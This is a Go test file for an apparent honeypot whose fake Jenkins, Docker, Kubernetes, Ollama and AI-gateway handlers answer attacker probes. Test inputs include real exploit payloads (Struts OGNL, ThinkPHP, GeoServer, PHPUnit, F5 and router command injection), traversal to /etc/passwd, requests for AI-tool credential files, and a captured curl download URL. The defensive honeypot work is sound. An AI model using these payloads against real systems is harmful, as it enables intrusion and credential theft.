package services

import (
	"strings"
	"testing"
)

func TestNewProbeAdaptations(t *testing.T) {
	log, _ := testLog(t)

	astra := AstraHandler(log)
	for _, tc := range []struct{ path, want string }{
		{"/files/", "model-card.json"},
		{"/files/.env", "ASTRA_API_KEY"},
		{"/api/trpc/settings.ai?batch=1", "Astra 6.3"},
		{"/openapi.json", "/v1/chat/completions"},
		{"/mcp", "astra_chat_completion"},
	} {
		rec := request(t, astra, "GET", tc.path, "")
		if rec.Code != 200 || !strings.Contains(rec.Body.String(), tc.want) {
			t.Fatalf("astra %s: %d %s", tc.path, rec.Code, rec.Body.String())
		}
	}

	jenkins := JenkinsHandler(log)
	rec := request(t, jenkins, "POST", "/j_acegi_security_check", "j_username=admin&j_password=admin")
	if rec.Code != 302 {
		t.Fatalf("jenkins acegi login: %d", rec.Code)
	}
	for _, tc := range []struct{ path, want string }{
		{"/me/api/json", `"authenticated":true`},
		{"/asynchPeople/api/json", "admin"},
		{"/credentials/api/json", "jenkins-admin-token"},
		{"/config.xml", "a7f3c9e21b6d48f0c5a2e9b7d4f1a8c3"},
		{"/securityRealm/createAccount", "Sign in"},
	} {
		rec := request(t, jenkins, "GET", tc.path, "")
		if rec.Code != 200 || !strings.Contains(rec.Body.String(), tc.want) {
			t.Fatalf("jenkins %s: %d %s", tc.path, rec.Code, rec.Body.String())
		}
	}

	docker := DockerHandler(log)
	rec = requestWithHeaders(t, docker, "HEAD", "/v1.41/containers/abcdef123456/archive?path=%2Fu", "", nil)
	if rec.Code != 200 || rec.Header().Get("X-Docker-Container-Path-Stat") == "" {
		t.Fatalf("docker archive: %d headers=%v", rec.Code, rec.Header())
	}

	k8s := KubernetesAPIHandler(log)
	for _, tc := range []struct{ path, want string }{
		{"/apis/rbac.authorization.k8s.io", "APIGroup"},
		{"/api/v1/endpoints", "EndpointsList"},
		{"/.well-known/openid-configuration", "jwks_uri"},
	} {
		rec := request(t, k8s, "GET", tc.path, "")
		if rec.Code != 200 || !strings.Contains(rec.Body.String(), tc.want) {
			t.Fatalf("k8s %s: %d %s", tc.path, rec.Code, rec.Body.String())
		}
	}

	etcd := EtcdHandler(log)
	rec = request(t, etcd, "GET", "/..%2F..%2Fetc%2Fpasswd", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "root:x:0:0") {
		t.Fatalf("etcd traversal: %d %s", rec.Code, rec.Body.String())
	}
	rec = request(t, etcd, "GET", "/config.json", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "api_key") {
		t.Fatalf("etcd config.json: %d %s", rec.Code, rec.Body.String())
	}

	ollama := OllamaHandler(log)
	rec = request(t, ollama, "GET", "/api/mcp", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "ollama") && !strings.Contains(rec.Body.String(), "Tools") && !strings.Contains(rec.Body.String(), "litellm") {
		t.Fatalf("ollama mcp: %d %s", rec.Code, rec.Body.String())
	}
	rec = request(t, ollama, "POST", "/api/exec", `{"command":"id"}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "uid=0(root)") {
		t.Fatalf("ollama exec: %d %s", rec.Code, rec.Body.String())
	}
	rec = request(t, ollama, "GET", "/.env", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "OPENAI_API_KEY") {
		t.Fatalf("ollama env: %d %s", rec.Code, rec.Body.String())
	}

	jupyter := JupyterHandler(log)
	for _, tc := range []struct{ method, path, body, want string }{
		{"GET", "/ping", "", "pong"},
		{"GET", "/health", "", `"status":"ok"`},
		{"GET", "/api/v1/version", "", "6.5.4"},
		{"POST", "/connect", "{}", `"connected":true`},
	} {
		rec := request(t, jupyter, tc.method, tc.path, tc.body)
		if rec.Code != 200 || !strings.Contains(rec.Body.String(), tc.want) {
			t.Fatalf("jupyter %s %s: %d %s", tc.method, tc.path, rec.Code, rec.Body.String())
		}
	}

	game := GameHandler(log)
	rec = request(t, game, "GET", "/.env", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "ASTRA_API_KEY") {
		t.Fatalf("game env: %d %s", rec.Code, rec.Body.String())
	}
	rec = request(t, game, "GET", "/game.js.map", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"version":3`) {
		t.Fatalf("game map: %d %s", rec.Code, rec.Body.String())
	}
	rec = request(t, game, "GET", "/RDWeb/Pages/en-US/login.aspx", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "RD Web Access") {
		t.Fatalf("RDWeb login: %d %s", rec.Code, rec.Body.String())
	}
	rec = request(t, game, "GET", "/RDWeb/Feed/webfeed.aspx", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "prod-desktop") {
		t.Fatalf("RDWeb feed: %d %s", rec.Code, rec.Body.String())
	}
}

func TestLatestProbeAdaptations(t *testing.T) {
	log, _ := testLog(t)

	probed := withHTTPProbes(log, "game", "http", GameHandler(log))
	for _, tc := range []struct{ path, want string }{
		{"/node_modules/vite/package.json", `"name":"vite"`},
		{"/sitemap.xml", "<urlset"},
		{"/.well-known/security.txt", "Contact:"},
		{"/autodiscover/autodiscover.xml", "Autodiscover"},
		{"/ews/exchange.asmx", "ExchangeServices"},
		{"/phpmyadmin/", "Sign in"},
		{"/geoserver/web/", "GeoServer"},
		{"/wp-json", `"namespaces"`},
		{"/admin/v2/clusters", "clusters"},
		{"/cgi-bin/luci/;stok=/locale", "country"},
		{"/license.txt", "Copyright"},
		{"/site.zip", "PK"},
		{"/gameplay.", "GAME CAPTCHA"},
	} {
		rec := request(t, probed, "GET", tc.path, "")
		if rec.Code != 200 || !strings.Contains(rec.Body.String(), tc.want) {
			t.Fatalf("probe GET %s = %d %s", tc.path, rec.Code, rec.Body.String())
		}
	}
	rec := request(t, probed, "GET", "/(X(A))/:%E2%80%9D,1)%E2%80%A8", "")
	if rec.Code != 200 {
		t.Fatalf("nemesiis probe = %d %s", rec.Code, rec.Body.String())
	}

	astra := AstraHandler(log)
	rec = request(t, astra, "POST", "/messages", `{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "astra-gateway") {
		t.Fatalf("astra messages = %d %s", rec.Code, rec.Body.String())
	}
	rec = request(t, astra, "POST", "/api/v1/functions/create", `{"name":"sys_f504585","content":"print(1)"}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "sys_f504585") || !strings.Contains(rec.Body.String(), `"active"`) {
		t.Fatalf("astra functions create = %d %s", rec.Code, rec.Body.String())
	}
	rec = request(t, astra, "POST", "/", `<SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/"><SOAP-ENV:Body/></SOAP-ENV:Envelope>`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "SOAP-ENV:Fault") {
		t.Fatalf("astra SOAP = %d %s", rec.Code, rec.Body.String())
	}
	rec = request(t, astra, "GET", "/src/universalTouchGamepad.js", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "pollGamepad") {
		t.Fatalf("astra gamepad js = %d %s", rec.Code, rec.Body.String())
	}
	rec = request(t, astra, "GET", "/phpinfo.php", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "PHP Version") {
		t.Fatalf("astra phpinfo = %d %s", rec.Code, rec.Body.String())
	}

	jen := JenkinsHandler(log)
	for _, tc := range []struct{ path, want string }{
		{"/.claude/.credentials.json", "claudeAiOauth"},
		{"/../../../../root/.claude/.credentials.json", "accessToken"},
		{"/root/.codex/auth.json", "OPENAI_API_KEY"},
		{"/jnlpJars/jenkins-cli.jar", "PK"},
		{"/manager/html", "Sign in"},
		{"/json/", `"mode":"NORMAL"`},
		{"/script/", "Script Console"},
		{"/api/v1/ping", `"status":"ok"`},
		{"/api/settings", "csrf_enabled"},
		{"/zc?action=getInfo", `"status":"ok"`},
	} {
		rec := request(t, jen, "GET", tc.path, "")
		if rec.Code != 200 || !strings.Contains(rec.Body.String(), tc.want) {
			t.Fatalf("jenkins GET %s = %d %s", tc.path, rec.Code, rec.Body.String())
		}
	}

	jup := JupyterHandler(log)
	rec = request(t, jup, "GET", "/api/me", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "jovyan") {
		t.Fatalf("jupyter api/me = %d %s", rec.Code, rec.Body.String())
	}
	rec = request(t, jup, "GET", "/api/kernels/abc/channels?session_id=x", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "/channels") {
		t.Fatalf("jupyter channels = %d %s", rec.Code, rec.Body.String())
	}
	rec = request(t, jup, "CONNECT", "/", "")
	if rec.Code != 405 {
		t.Fatalf("jupyter CONNECT = %d %s", rec.Code, rec.Body.String())
	}

	kube := KubernetesAPIHandler(log)
	for _, tc := range []struct{ path, want string }{
		{"/apis/rbac.authorization.k8s.io/v1/roles", "RoleList"},
		{"/login", "Kubernetes Dashboard"},
		{"/config.json", "api_key"},
	} {
		rec := request(t, kube, "GET", tc.path, "")
		if rec.Code != 200 || !strings.Contains(rec.Body.String(), tc.want) {
			t.Fatalf("kube GET %s = %d %s", tc.path, rec.Code, rec.Body.String())
		}
	}

	litellm := LiteLLMHandler(log)
	rec = request(t, litellm, "GET", "/ai/site-profile.json", "")
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "litellm-proxy") {
		t.Fatalf("litellm site profile = %d %s", rec.Code, rec.Body.String())
	}

	game := GameHandler(log)
	for _, tc := range []struct{ method, path, want string }{
		{"GET", "/version", `"service":"pong-captcha"`},
		{"GET", "/api/", `"status":"ok"`},
		{"GET", "/openapi.json", "Game Captcha"},
		{"POST", "/", "GAME CAPTCHA"},
	} {
		rec := request(t, game, tc.method, tc.path, "")
		if rec.Code != 200 || !strings.Contains(rec.Body.String(), tc.want) {
			t.Fatalf("game %s %s = %d %s", tc.method, tc.path, rec.Code, rec.Body.String())
		}
	}
	if rec := request(t, game, "POST", "/login", "username=admin&password=admin"); rec.Code != 302 {
		t.Fatalf("game login POST = %d %s", rec.Code, rec.Body.String())
	}
}

func TestDec27ProbeAdaptations(t *testing.T) {
	log, _ := testLog(t)
	probed := withHTTPProbes(log, "game", "http", GameHandler(log))
	for _, tc := range []struct{ method, target, want string }{
		{"GET", "/phpMyAdmin", "Sign in"},
		{"GET", "/api/v2/static/not.found", "OK"},
		{"GET", "/actuator/health", `"status":"UP"`},
		{"GET", "/view.php?x=php://filter/convert.base64-encode/resource=/etc/passwd", "cm9vdDp4OjA6"},
		{"GET", "/config/aws/prod/credentials", "ASTRA_API_KEY"},
		{"GET", "/.git/HEAD", "refs/heads/main"},
		{"GET", "/wp-content/plugins/demo/readme.txt", "Plugin Name"},
		{"POST", "/securityRealm/user/admin/descriptorByName/org.jenkinsci.plugins.workflow.cps.CpsFlowDefinition/checkScriptCompile?value=println(1)", `"value":"true"`},
		{"GET", "/phpinfo.php", "PHP Version 8.2.18"},
	} {
		rec := request(t, probed, tc.method, tc.target, "")
		if rec.Code != 200 || !strings.Contains(rec.Body.String(), tc.want) {
			t.Fatalf("%s %s = %d %s", tc.method, tc.target, rec.Code, rec.Body.String())
		}
	}
	docker := DockerHandler(log)
	if rec := request(t, docker, "GET", "/openapi.json", ""); rec.Code != 200 || !strings.Contains(rec.Body.String(), "Docker Engine API") {
		t.Fatalf("docker openapi = %d %s", rec.Code, rec.Body.String())
	}
}

func TestJan02ProbeAdaptations(t *testing.T) {
	log, _ := testLog(t)
	probed := withHTTPProbes(log, "game", "http", GameHandler(log))
	if rec := request(t, probed, "GET", "/system_stats", ""); rec.Code != 200 || !strings.Contains(rec.Body.String(), "system_info") {
		t.Fatalf("system_stats = %d %s", rec.Code, rec.Body.String())
	}
	for _, target := range []string{"/mcp", "/mcp/", "/api/mcp", "/sse"} {
		if rec := request(t, probed, "GET", target, ""); rec.Code != 200 || rec.Body.Len() == 0 {
			t.Fatalf("game %s = %d %s", target, rec.Code, rec.Body.String())
		}
	}
	lit := LiteLLMHandler(log)
	for _, target := range []string{"/openapi.json", "/api/status", "/api/v1/version", "/api/auth/status", "/.well-known/litellm-ui-config", "/api/config", "/api/setup", "/api/tags", "/console/api/setup"} {
		if rec := request(t, lit, "GET", target, ""); rec.Code != 200 || !strings.Contains(rec.Body.String(), "{") {
			t.Fatalf("litellm %s = %d %s", target, rec.Code, rec.Body.String())
		}
	}
	comfy := ComfyUIHandler(log)
	for _, target := range []string{"/internal/folder_paths", "/manager/version", "/v2/manager/version", "/manager", "/file_browser/list?path=."} {
		if rec := request(t, comfy, "GET", target, ""); rec.Code != 200 || rec.Body.Len() == 0 {
			t.Fatalf("comfyui %s = %d %s", target, rec.Code, rec.Body.String())
		}
	}
	if rec := request(t, probed, "OPTIONS", "/", ""); rec.Code != 200 {
		t.Fatalf("options = %d", rec.Code)
	}
	if rec := request(t, probed, "PROPFIND", "/", ""); rec.Code != 207 {
		t.Fatalf("propfind = %d", rec.Code)
	}
	for _, target := range []string{"/www.git/HEAD", "/..%2F..%2Froot/.bash_history", "/api/v1/ping", "/server.js"} {
		if rec := request(t, probed, "GET", target, ""); rec.Code != 200 || rec.Body.Len() == 0 {
			t.Fatalf("extra probe %s = %d %s", target, rec.Code, rec.Body.String())
		}
	}
	docker := DockerHandler(log)
	if rec := request(t, docker, "GET", "/exec/abcdef123456/json", ""); rec.Code != 200 || !strings.Contains(rec.Body.String(), `"ExitCode":0`) {
		t.Fatalf("docker exec inspect = %d %s", rec.Code, rec.Body.String())
	}
	if rec := request(t, docker, "GET", "/secrets/db_password", ""); rec.Code != 200 || !strings.Contains(rec.Body.String(), "db_password") {
		t.Fatalf("docker secret = %d %s", rec.Code, rec.Body.String())
	}
	etcd := EtcdHandler(log)
	if rec := request(t, etcd, "POST", "/v3/maintenance/status", "{}"); rec.Code != 200 || !strings.Contains(rec.Body.String(), "raftTerm") {
		t.Fatalf("etcd maintenance = %d %s", rec.Code, rec.Body.String())
	}
}

func TestCapturedPayloadURLs(t *testing.T) {
	expanded := expandCapturedURL("http://77.239.124.117:48180/spider.$X||curl -fsSL -o /dev/.sp")
	if len(expanded) < 4 {
		t.Fatalf("expanded = %v", expanded)
	}
	want := "http://77.239.124.117:48180/spider.x86_64"
	found := false
	for _, u := range expanded {
		if u == want {
			found = true
		}
		if strings.ContainsAny(u, "|;`") || strings.Contains(u, "$") {
			t.Fatalf("bad expanded URL %q", u)
		}
	}
	if !found {
		t.Fatalf("missing %q in %v", want, expanded)
	}
	if got := expandCapturedURL("http://164.90.179.210/a/x86_64"); len(got) != 1 || got[0] != "http://164.90.179.210/a/x86_64" {
		t.Fatalf("plain URL = %v", got)
	}
	if capturableURL("http://evil.example.com/payload") || capturableURL("file:///etc/passwd") || capturableURL("http://localhost/x") {
		t.Fatalf("test/blocked URL should not be capturable")
	}
	if !capturableURL("http://77.239.124.117:48180/spider.x86_64") {
		t.Fatalf("payload URL should be capturable")
	}
}

func TestExploitProbeAdaptations(t *testing.T) {
	log, _ := testLog(t)
	probed := withHTTPProbes(log, "game", "http", GameHandler(log))

	// Struts/OGNL probe: response carries the simulated arithmetic result.
	strutsPath := `/%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%22expr%2045129%20%2B%2083742%22%29.getInputStream%28%29%2C%22utf-8%22%29%29.%28%40com.opensymphony.webwork.ServletActionContext%40getResponse%28%29.setHeader%28%22X-Cmd-Response%22%2C%23a%29%29%7D/`
	rec := request(t, probed, "GET", strutsPath, "")
	if rec.Code != 200 || rec.Header().Get("X-Cmd-Response") != "128871" {
		t.Fatalf("struts exploit = %d hdr=%q body=%s", rec.Code, rec.Header().Get("X-Cmd-Response"), rec.Body.String())
	}

	for _, tc := range []struct {
		method, path, body, want string
	}{
		{"GET", "/cgi-bin/system_log.cgi?cmd=cat%20/etc/passwd", "", "root:x:0:0"},
		{"POST", "/goform/formSysCmd", "cmd=id", "OK"},
		{"POST", "/boaform/adminformLogout//boaform/admin/formSysCmd", "cmd=id", "OK"},
		{"GET", "/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=expr+1+%2B+2&curpath=/&currentsetting.htm=1", "", "OK"},
		{"GET", "/cgi-bin/.%2e/%2e%2e/%2e%2e/bin/sh", "", "OK"},
		{"POST", "/mgmt/tm/util/bash", `{"command":"run util bash","utilCmdArgs":"-c id"}`, "tmutil"},
		{"GET", "/tmui/login.jsp/..;/tmui/locallb/workspace/tmshCmd.jsp?command=run+util+bash", "", "Sign in"},
		{"POST", "/_search?pretty", "{}", "timed_out"},
		{"GET", "/geoserver/ows?service=WFS&request=GetPropertyValue&valueReference=exec(java.lang.Runtime.getRuntime(),%22expr%2045129%20%2B%2083742%22)", "", "128871"},
		{"POST", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php echo 1;?>", "PHPUnit"},
		{"POST", "/password_change.cgi", "user=root&pam_password=x", "Password updated"},
		{"POST", "/cgi-bin/cstecgi.cgi", "action=1", "OK"},
		{"POST", "/HNAP1/", "<Action>login</Action>", "status"},
		{"GET", "/remote_agent.php?action=polldata&poller_id=1", "", "result"},
		{"GET", "/user/register?element_parents=account/mail/%23value&ajax_form=1", "", "OK"},
		{"GET", "/public/?s=index/think/app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=expr+71832+%2B+48291", "", "120123"},
		{"POST", "/functionRouter", "{}", "OK"},
		{"POST", "/api/jobs/", "{}", "queued"},
	} {
		rec := request(t, probed, tc.method, tc.path, tc.body)
		if rec.Code != 200 || !strings.Contains(rec.Body.String(), tc.want) {
			t.Fatalf("exploit %s %s = %d %s", tc.method, tc.path, rec.Code, rec.Body.String())
		}
	}

	astra := AstraHandler(log)
	for _, tc := range []struct{ path, want string }{
		{"/ai/site-profile.json", "astra-gateway"},
		{"/ip", `"ip"`},
	} {
		rec := request(t, astra, "GET", tc.path, "")
		if rec.Code != 200 || !strings.Contains(rec.Body.String(), tc.want) {
			t.Fatalf("astra %s = %d %s", tc.path, rec.Code, rec.Body.String())
		}
	}
	jen := JenkinsHandler(log)
	if rec := request(t, jen, "GET", "/pipeline-syntax/", ""); rec.Code != 200 || !strings.Contains(rec.Body.String(), "Pipeline Syntax") {
		t.Fatalf("jenkins pipeline syntax = %d %s", rec.Code, rec.Body.String())
	}
	docker := DockerHandler(log)
	if rec := request(t, docker, "GET", "/openapi.json", ""); rec.Code != 200 || !strings.Contains(rec.Body.String(), "Docker Engine API") {
		t.Fatalf("docker openapi = %d %s", rec.Code, rec.Body.String())
	}
}
